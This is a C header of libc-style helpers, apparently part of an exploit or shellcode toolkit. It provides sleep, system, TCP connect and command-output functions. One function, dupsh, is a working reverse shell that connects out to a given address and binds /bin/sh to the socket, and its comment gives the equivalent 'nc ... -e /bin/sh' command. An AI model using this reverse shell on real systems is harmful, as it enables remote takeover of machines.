#pragma once

#include "stdio.h"

struct timespec
{
	long tv_sec;  /* Seconds.  */
	long tv_nsec; /* Nanoseconds.  */
};

STATIC_INLINE int __clock_nanosleep(int clk, int flags, const struct timespec *req, struct timespec *rem)
{
	return -__syscall(__NR_nanosleep, req, rem);
}

STATIC_INLINE int nanosleep(const struct timespec *req, struct timespec *rem)
{
	return __syscall_ret(-__clock_nanosleep(0, 0, req, rem));
}

STATIC_INLINE unsigned int sleep(unsigned int seconds)
{
	struct timespec tv = {.tv_sec = seconds, .tv_nsec = 0};
	if (nanosleep(&tv, &tv))
		return tv.tv_sec;
	return 0;
}

STATIC_INLINE long wait(int *status)
{
	return waitpid((long)-1, status, 0);
}

STATIC_INLINE void system(char *cmd)
{
	long pid = fork();
	char *argv[] = {"sh", "-c", cmd, NULL};
	if (!pid)
	{
		execve("/bin/sh", argv, NULL);
		exit(0);
	}
	wait(NULL);
}

/**
 * @brief tcp connect. for example: connect_tcp(127, 0, 0, 1, 13337)
 * 
 * @param a1 
 * @param a2 
 * @param a3 
 * @param a4 
 * @param port 
 * @return return fd if success else -1
 */
STATIC_INLINE int connect_tcp(u8 a1, u8 a2, u8 a3, u8 a4, u16 port)
{
	int fd = socket(2, 1, 0);
	u8 addr[0x20] = {0x2, 0x0};
	addr[2] = port >> 8;
	addr[3] = port & 0xff;
	addr[4] = a1;
	addr[5] = a2;
	addr[6] = a3;
	addr[7] = a4;
	int res = connect(fd, addr, 0x10);
	if (res < 0)
	{
		close(fd);
		return res;
	}
	return fd;
}

/**
 * @brief pop reverse shell, for example, dupsh(127, 0, 0, 1, 13337) is equal to nc 127.0.0.1 13337 -e /bin/sh
 * @param a1 ip 1 byte
 * @param a2 ip 2 byte
 * @param a3 ip 3 byte
 * @param a4 ip 4 byte
 * @param port port
 * @return
 */
STATIC_INLINE void dupsh(u8 a1, u8 a2, u8 a3, u8 a4, u16 port)
{
	long pid = fork();
	if (!pid)
	{
		int fd;
		fd = connect_tcp(a1, a2, a3, a4, port);
		if (fd < 0)
		{
			die("connect_tcp error");
		}
		dup2(fd, 0);
		dup2(fd, 1);
		dup2(fd, 2);
		execve("/bin/sh", NULL, NULL);
		exit(0);
	}
	wait(NULL);
}

#define POPEN_BUF_LEN 0x1000
/**
 * @brief execute command and return output, if error occurs, return NULL
 * 
 * @param cmd cmd string
 * @return char*: output string
 */
STATIC_INLINE char *popen_r(const char *cmd)
{
	int pid;
	int stdout_fd[2];
	int stderr_fd[2];
	char *popen_buf = (char *)-1;
	while (popen_buf == (char *)-1)
		popen_buf = get_mmap_rw(0, POPEN_BUF_LEN);
	pipe(stdout_fd);
	pipe(stderr_fd);

	char *argv[] = {"sh", "-c", cmd, NULL};
	pid = fork();
	if (!pid)
	{
		close(stdout_fd[0]);
		close(stderr_fd[0]);
		dup2(stdout_fd[1], 1);
		dup2(stderr_fd[1], 2);
		execve("/bin/sh", argv, NULL);
		exit(1);
	}
	else
	{
#define F_SETFL 4
#define O_NONBLOCK 04000
		fcntl(stdout_fd[0], F_SETFL, O_NONBLOCK);
		fcntl(stderr_fd[0], F_SETFL, O_NONBLOCK);
		close(stdout_fd[1]);
		close(stderr_fd[1]);
		wait(NULL);
		int i = 0;
		for (; i < POPEN_BUF_LEN; i++)
		{
			if (read(stderr_fd[0], &popen_buf[i], 1) != 1)
			{
				break;
			}
		}
		if (strlen(popen_buf) != 0)
		{
			puts(popen_buf);
			close(stdout_fd[0]);
			close(stderr_fd[0]);
			return NULL;
		}
		memset(popen_buf, 0, POPEN_BUF_LEN);
		i = 0;
		for (; i < POPEN_BUF_LEN; i++)
		{
			if (read(stdout_fd[0], &popen_buf[i], 1) != 1)
			{
				break;
			}
		}
		close(stdout_fd[0]);
		close(stderr_fd[0]);
	}
	return popen_buf;
}

/**
 * @brief Get current shell's pid, it's equal to 'echo $$'
 * 
 * @return current shell's pid if success else -1
 */
STATIC_INLINE int get_cur_shell_pid()
{
	char *res = popen_r("echo $$");
	if (res != 0) {
		return atoi(res);
	}
	return -1;
}


#ifndef USE_MALLOC
#define USE_MALLOC 0
#endif

#if USE_MALLOC




#endif
